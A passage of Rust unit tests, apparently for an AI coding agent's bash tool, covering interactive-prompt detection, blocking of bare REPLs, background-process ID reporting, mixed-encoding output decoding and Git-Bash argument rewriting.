            Some(InteractiveFingerprint::TrailingPrompt(_))
        ));
        assert!(matches!(
            detect_interactive_prompt_or_tui(b"Python 3.12\n>>>", b""),
            Some(InteractiveFingerprint::TrailingPrompt(_))
        ));

        // 3. Complete log lines ending with a newline (\n or \r\n or with trailing ANSI codes) must NEVER be treated as interactive prompts
        assert!(detect_interactive_prompt_or_tui(
            b"[INFO] testing auth module with password:\n",
            b""
        )
        .is_none());
        assert!(
            detect_interactive_prompt_or_tui(b"[INFO] windows log ending with crlf:\r\n", b"")
                .is_none()
        );
        assert!(detect_interactive_prompt_or_tui(
            b"\x1b[32m[INFO]\x1b[0m prompt was: Do you want to continue? [y/N]\x1b[0m\n",
            b""
        )
        .is_none());
        assert!(detect_interactive_prompt_or_tui(
            b"\x1b[32m[INFO]\x1b[0m prompt with crlf: Do you want to continue? [y/N]\x1b[0m\r\n",
            b""
        )
        .is_none());
        assert!(detect_interactive_prompt_or_tui(
            b"Executed query >>> select * from users;\n",
            b""
        )
        .is_none());

        // 4. Colored prompts with ANSI codes but NO newline must be recognized properly
        assert!(matches!(
            detect_interactive_prompt_or_tui(b"\x1b[1;33mEnter Password:\x1b[0m ", b""),
            Some(InteractiveFingerprint::TrailingPrompt(_))
        ));
        assert!(matches!(
            detect_interactive_prompt_or_tui(b"\x1b[36mProceed? [y/N]\x1b[0m", b""),
            Some(InteractiveFingerprint::TrailingPrompt(_))
        ));

        // 5. Normal compile / test output should not match
        assert!(detect_interactive_prompt_or_tui(
            b"Compiling jeikcode v0.1.0\nFinished dev [unoptimized + debuginfo]",
            b""
        )
        .is_none());
        assert!(detect_interactive_prompt_or_tui(b"test result: ok. 42 passed", b"").is_none());
    }

    #[test]
    fn strip_ansi_codes_removes_csi_and_osc() {
        assert_eq!(strip_ansi_codes("\x1b[31mRed\x1b[0m Text"), "Red Text");
        assert_eq!(strip_ansi_codes("\x1b[1;32;40mBold\x1b[0m"), "Bold");
        assert_eq!(strip_ansi_codes("Normal text"), "Normal text");
    }

    #[test]
    fn fallback_command_invocations_extracts_bin_and_args_with_quotes() {
        let cmd = "node -e \"import('fs').then(console.log);\" && python -c 'print(1)'";
        let invs = fallback_command_invocations(cmd);
        assert_eq!(invs.len(), 2);
        assert_eq!(invs[0].0, "node");
        assert_eq!(invs[0].1, vec!["-e", "\"import('fs').then(console.log);\""]);
        assert_eq!(invs[1].0, "python");
        assert_eq!(invs[1].1, vec!["-c", "'print(1)'"]);
    }

    #[test]
    fn check_risky_interactive_command_allows_inline_eval_scripts() {
        // Complex multiline node -e with quotes
        let node_cmd = "node -e \"\nconst a = \\\"test\\\";\nconsole.log(a);\n\"";
        assert!(check_interactive_command(node_cmd).is_none());

        // Complex multiline python -c with quotes
        let py_cmd = "python -c \"\nimport os\nprint(os.getcwd())\n\"";
        assert!(check_interactive_command(py_cmd).is_none());

        // Bare REPLs without arguments MUST still be blocked
        assert!(check_interactive_command("node").is_some());
        assert!(check_interactive_command("python3").is_some());
        assert!(check_interactive_command("sqlite3").is_some());

        // Commands with arguments or pipes are allowed
        assert!(check_interactive_command("python3 script.py").is_none());
        assert!(check_interactive_command("echo 'select 1;' | sqlite3").is_none());
    }
}

#[cfg(test)]
mod background_pid_block_tests {
    use super::*;

    #[test]
    fn ps_w_rows_map_winpid_to_msys_pid() {
        // A REAL capture from this platform (Git Bash `ps -W`): the daemon-spawned
        // wrapper shows uid 0 (foreign MSYS session) while a native child carries the
        // user uid. Only the mapping matters here.
        let sample = "\
      PID    PPID    PGID     WINPID   TTY         UID    STIME COMMAND
  4227900       0       0      33596  ?              0 19:03:44 C:\\Program Files\\Git\\bin\\bash.exe
      676       1     676        416  ?         197108 19:03:43 /f/Python/Python312/python
";
        let map = parse_ps_w_ids(sample);
        assert_eq!(map.get(&33596), Some(&4227900));
        assert_eq!(map.get(&416), Some(&676));
        assert_eq!(map.get(&999_999), None);
    }

    #[test]
    fn workload_leaves_keep_the_process_the_command_started() {
        // wrapper -> inner bash -> python: the LEAF is the workload (killing it unwinds
        // the wrapper); killing the inner shell would orphan python.
        let rows = vec![
            (100u32, 1u32, "bash.exe".to_string()),
            (200, 100, "python.exe".to_string()),
        ];
        assert_eq!(
            workload_leaves(&rows),
            vec![(200, "python.exe".to_string())]
        );
    }

    #[test]
    fn workload_leaves_keep_siblings_and_drop_parents() {
        let rows = vec![
            (100u32, 1u32, "node.exe".to_string()),
            (200, 100, "esbuild.exe".to_string()),
            (300, 100, "worker.exe".to_string()),
        ];
        let leaves = workload_leaves(&rows);
        assert_eq!(leaves.len(), 2);
        assert!(leaves.iter().any(|(pid, _)| *pid == 200));
        assert!(leaves.iter().any(|(pid, _)| *pid == 300));
    }

    #[test]
    fn workload_leaves_drop_windows_console_hosts() {
        // Windows spawns a console host as a child of every console app; reporting it
        // would hand the model a useless pid next to the real workload.
        let rows = vec![
            (100u32, 1u32, "bash.exe".to_string()),
            (200, 100, "sleep.exe".to_string()),
            (300, 100, "conhost.exe".to_string()),
            (400, 100, "OpenConsole.exe".to_string()),
        ];
        assert_eq!(workload_leaves(&rows), vec![(200, "sleep.exe".to_string())]);
    }

    #[cfg(target_os = "windows")]
    #[test]
    fn windows_block_reports_both_ids_then_falls_back_to_the_tree_kill() {
        // Workload with a resolved Git-Bash pid → wrapper WinPID + workload IDs aligned with BOTH recipes.
        let one = render_background_pid_block(33596, &[(416, Some(676), "python".into())]);
        assert!(one.contains("WinPID 33596 (wrapper shell)"), "{one}");
        assert!(
            one.contains("676 (Git Bash) / WinPID 416 (python)"),
            "{one}"
        );
        assert!(one.contains("`kill 676` (Git Bash)"), "{one}");
        assert!(one.contains("`taskkill /F /T /PID 33596`"), "{one}");

        // No attributable child yet → wrapper WinPID + whole-tree kill only.
        let none = render_background_pid_block(33596, &[]);
        assert!(none.contains("WinPID 33596"), "{none}");
        assert!(none.contains("`taskkill /F /T /PID 33596`"), "{none}");

        // >3 workloads collapse with a count; the tree kill stays the complete recipe.
        let many: Vec<(u32, Option<u32>, String)> = (0..5)
            .map(|i| (400 + i, Some(700 + i), format!("w{i}")))
            .collect();
        let block = render_background_pid_block(33596, &many);
        assert!(block.contains("WinPID 33596 (wrapper shell)"), "{block}");
        assert!(block.contains("(+2 more)"), "{block}");
        assert!(block.contains("`taskkill /F /T /PID 33596`"), "{block}");

        // A workload with no MSYS pid must NOT advertise a `kill` recipe.
        let winpid_only = render_background_pid_block(33596, &[(416, None, "python".into())]);
        assert!(
            winpid_only.contains("WinPID 33596 (wrapper shell)"),
            "{winpid_only}"
        );
        assert!(winpid_only.contains("WinPID 416 (python)"), "{winpid_only}");
        assert!(!winpid_only.contains("`kill "), "{winpid_only}");
        assert!(
            winpid_only.contains("`taskkill /F /T /PID 33596`"),
            "{winpid_only}"
        );
    }

    #[cfg(not(target_os = "windows"))]
    #[test]
    fn unix_block_reports_the_process_group_recipe() {
        let block = render_background_pid_block(4242, &[]);
        assert!(
            block.contains("PID: 4242 (process-group leader)"),
            "{block}"
        );
        assert!(block.contains("`kill -TERM -4242`"), "{block}");
    }
}

#[cfg(test)]
mod mixed_encoding_tests {
    use super::*;

    #[test]
    fn a_legacy_line_does_not_mangle_neighbouring_utf8_lines() {
        // The reported bug: taskkill's localized (GBK) error line pulled the whole read
        // span into the GBK decoder, so the UTF-8 lines around it came back as mojibake.
        let (gbk, _, _) = encoding_rs::GB18030.encode("错误 err\n");
        let mut chunk = "中文行 first\n".as_bytes().to_vec();
        chunk.extend_from_slice(&gbk);
        chunk.extend_from_slice("中文行 last\n".as_bytes());

        let mut pending = Vec::new();
        let out = decode_stream_chunk(&mut pending, &chunk, true).expect("mixed chunk");
        assert!(out.contains("中文行 first"), "{out:?}");
        assert!(out.contains("中文行 last"), "{out:?}");
        assert!(out.contains("err"), "{out:?}");
        assert!(pending.is_empty());
    }

    #[test]
    fn a_pending_legacy_line_still_lets_utf8_lines_through() {
        // Streaming: a complete UTF-8 line must be emitted even while a later legacy line
        // is still incomplete (it waits for its own newline).
        let mut pending = Vec::new();
        let mut chunk = "第一行\n".as_bytes().to_vec();
        chunk.extend_from_slice(&encoding_rs::GB18030.encode("错误").0);
        let out = decode_stream_chunk(&mut pending, &chunk, false).expect("utf8 line");
        assert_eq!(out, "第一行\n");
        assert!(!pending.is_empty(), "legacy tail must stay buffered");
    }

    #[test]
    fn pure_spans_keep_the_previous_decoding() {
        // Pure UTF-8: byte-for-byte (fast path).
        assert_eq!(decode_mixed_span("héllo 世界\n".as_bytes()), "héllo 世界\n");
        // Pure legacy: the whole block still reaches the detector as ONE unit, so the
        // result is identical to the historical `decode_output` behavior.
        let (gbk, _, _) = encoding_rs::GB18030.encode("福建省新闻正文\n第二行\n");
        assert_eq!(decode_mixed_span(&gbk), decode_output(&gbk));
    }

    #[test]
    fn final_formatted_output_keeps_utf8_around_a_legacy_line() {
        // The model-visible path: `format_streams` decodes the captured buffers.
        let (gbk, _, _) = encoding_rs::GB18030.encode("错误 err\n");
        let mut stdout = "构建输出\n".as_bytes().to_vec();
        stdout.extend_from_slice(&gbk);
        let formatted = format_streams(&stdout, &[], Some((true, Some(0))), false);
        assert!(formatted.contains("构建输出"), "{formatted:?}");
        assert!(formatted.contains("err"), "{formatted:?}");
    }
}

#[cfg(test)]
mod msys_arg_rewrite_tests {
    use super::*;

    fn rewrite(cmd: &str, git_root: Option<&std::path::Path>) -> String {
        rewrite_msys_arg_conventions(cmd, git_root).into_owned()
    }

    #[test]
    fn double_slash_switches_fold_to_single_slash() {
        // The Git-Bash convention: `//F` meant `/F` while the runtime folded the doubled
        // slash. Conversion is off now, so the fold happens here.
        assert_eq!(
            rewrite("taskkill //F //PID 123", None),
            "taskkill /F /PID 123"
        );
        assert_eq!(
            rewrite("msbuild //NOLOGO //t:Build", None),
            "msbuild /NOLOGO /t:Build"
        );
        assert_eq!(rewrite("cmd //c ver", None), "cmd /c ver");
        // A deeper path is NOT the convention — leave `//server/share` alone.
        assert_eq!(rewrite("cd //server/share", None), "cd //server/share");
        // Literal payload (single quotes, heredoc bodies) is never touched.
        assert_eq!(rewrite("echo '//F'", None), "echo '//F'");
        assert_eq!(rewrite("cat <<EOF\n//F\nEOF", None), "cat <<EOF\n//F\nEOF");
        // Nothing to do → borrowed, not rebuilt.
        assert!(matches!(
            rewrite_msys_arg_conventions("echo plain", None),
            Cow::Borrowed(_)
        ));
    }

    #[test]
    fn dev_null_becomes_nul_only_for_native_programs() {
        let root = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(root.path().join("usr/bin")).unwrap();
        std::fs::write(root.path().join("usr/bin/grep.exe"), b"").unwrap();
        std::fs::write(root.path().join("usr/bin/head.exe"), b"").unwrap();
        let root = root.path();

        // Native program (not in the MSYS tree) → `NUL`, so `-o` really discards.
        assert_eq!(
            rewrite("curl -s -o /dev/null http://x", Some(root)),
            "curl -s -o NUL http://x"
        );
        assert_eq!(
            rewrite(
                "python app.py > out.log && curl -o /dev/null http://x",
                Some(root)
            ),
            "python app.py > out.log && curl -o NUL http://x"
        );
        // MSYS tool → POSIX spelling kept (`NUL` would be a plain filename for it).
        assert_eq!(
            rewrite("grep -f /dev/null x", Some(root)),
            "grep -f /dev/null x"
        );
        assert_eq!(
            rewrite("head -c 1 /dev/null", Some(root)),
            "head -c 1 /dev/null"
        );
        // Redirect targets belong to bash — never rewritten.
        assert_eq!(
            rewrite("curl -s http://x > /dev/null", Some(root)),
            "curl -s http://x > /dev/null"
        );
        // Without a Git root the program cannot be classified → leave as written (a miss,
        // never corruption).
        assert_eq!(
            rewrite("curl -o /dev/null http://x", None),
            "curl -o /dev/null http://x"
        );
        // A wrapper + assignment still resolves to the REAL program: `env FOO=1 curl` →
        // native (rewrite), `env FOO=1 grep -f` → MSYS (keep).
        assert_eq!(
            rewrite("env FOO=1 curl -o /dev/null http://x", Some(root)),
            "env FOO=1 curl -o NUL http://x"
        );
        assert_eq!(
            rewrite("env -i grep -f /dev/null x", Some(root)),
            "env -i grep -f /dev/null x"
        );
    }

    #[test]
    fn bash_schema_and_scheduling_hooks_lock_terminal_wave_without_priority_params() {
        let schema = BashTool.parameters_schema();
        let props = &schema["properties"];
        assert!(props.get("priority").is_none());
        assert!(props.get("require_prior_success").is_none());

        assert!(BashTool.is_terminal_wave(r#"{"command":"echo 1"}"#));
        assert!(BashTool.is_terminal_wave(r#"{"command":"npm run dev","run_mode":"service"}"#));
        assert_eq!(BashTool.execution_priority(r#"{"command":"echo 1"}"#), -1);
        assert_eq!(
            BashTool.execution_priority(r#"{"command":"echo 1","priority":15}"#),
            -1
        );
        assert!(!BashTool.require_prior_success(r#"{"command":"echo 1"}"#));
        assert!(
            !BashTool.require_prior_success(r#"{"command":"echo 1","require_prior_success":true}"#)
        );

        let desc = shell_tool_description(false, false, false);
        assert!(!desc.contains("Within a batch, run_command always executes after all other tools"));
        assert!(!desc.contains("For high-impact or irreversible commands"));
    }
}
